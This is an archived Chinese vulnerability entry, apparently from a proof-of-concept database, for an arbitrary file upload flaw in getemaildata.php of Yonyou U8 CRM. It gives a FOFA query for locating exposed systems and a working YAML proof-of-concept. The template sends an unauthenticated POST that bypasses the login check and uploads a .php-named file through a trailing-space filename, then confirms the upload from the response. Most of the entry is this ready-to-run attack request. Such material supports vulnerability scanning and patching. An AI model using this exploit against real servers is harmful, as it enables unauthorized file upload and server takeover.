---
title: 'yonyou-u8-crm-getemaildata-uploadfile: 用友 U8 CRM客户关系管理系统 getemaildata.php 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 CRM客户关系管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-crm-getemaildata-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/ZBz00z4ZuVgloYN_XqdTYMQoN3vG_T9PjJMTu-ugwIFgLTxrYDYot56lWTiaIJs09EsRw-bgKcfLuw4TifPTXKh_QQ0Fg0cpdSBB3BoyCRPs9YI7OgNRqRS-ViVGB2oxwT9TE1MnO1qvw3dcHcsNc_PcaiDTLmEFUIYPHn7u0Di-T1yShUWd
references:
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetemaildata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://zhuanlan.zhihu.com/p/658375609
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/kalixcn/p/18081481
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-26308
- https://blog.csdn.net/holyxp/article/details/133348934
- https://www.cnblogs.com/lizongxin/p/17152772.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
- https://blog.csdn.net/weixin_68647219/article/details/133638721
---

# yonyou-u8-crm-getemaildata-uploadfile: 用友 U8 CRM客户关系管理系统 getemaildata.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZBz00z4ZuVgloYN_XqdTYMQoN3vG_T9PjJMTu-ugwIFgLTxrYDYot56lWTiaIJs09EsRw-bgKcfLuw4TifPTXKh_QQ0Fg0cpdSBB3BoyCRPs9YI7OgNRqRS-ViVGB2oxwT9TE1MnO1qvw3dcHcsNc_PcaiDTLmEFUIYPHn7u0Di-T1yShUWd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 CRM客户关系管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 U8 CRM客户关系管理系统 getemaildata.php 文件存在任意文件上传漏洞，攻击者通过漏洞可以获取到服务器权限，攻击服务器FOFA: body="用友U8CRM"

## PoC

```yaml
id: yonyou-u8-crm-getemaildata-uploadfile

info:
  name: 用友 U8 CRM客户关系管理系统 getemaildata.php 任意文件上传漏洞
  author: peiqi
  severity: high
  verified: true
  description: |
    用友 U8 CRM客户关系管理系统 getemaildata.php 文件存在任意文件上传漏洞，攻击者通过漏洞可以获取到服务器权限，攻击服务器
    FOFA: body="用友U8CRM"
  reference:
    - https://peiqi.wgpsec.org/wiki/oa/用友OA/用友%20U8%20CRM客户关系管理系统%20getemaildata.php%20任意文件上传漏洞.html
  tags: yonyou,fileupload
  created: 2023/08/13

set:
  randstr: randomLowercase(8)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /ajax/getemaildata.php?DontCheckLogin=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.php \"\r\n\
        Content-Type: text/plain\r\n\
        \r\n\
        {{randbody}}\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        "
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"success":true') && 
      response.body.bcontains(b'.tmp.mht"') &&
      response.body.bcontains(b'"filePath":')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-getemaildata-uploadfile-用友-u8-crm客户关系管理系统-getemaildata-php-任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-u8-crm-getemaildata-uploadfile-用友-u8-crm客户关系管理系统-getemaildata-php-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-crm-getemaildata-fileupload.yaml
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetemaildata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://zhuanlan.zhihu.com/p/658375609
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/kalixcn/p/18081481
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-26308
- https://blog.csdn.net/holyxp/article/details/133348934
- https://www.cnblogs.com/lizongxin/p/17152772.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
- https://blog.csdn.net/weixin_68647219/article/details/133638721
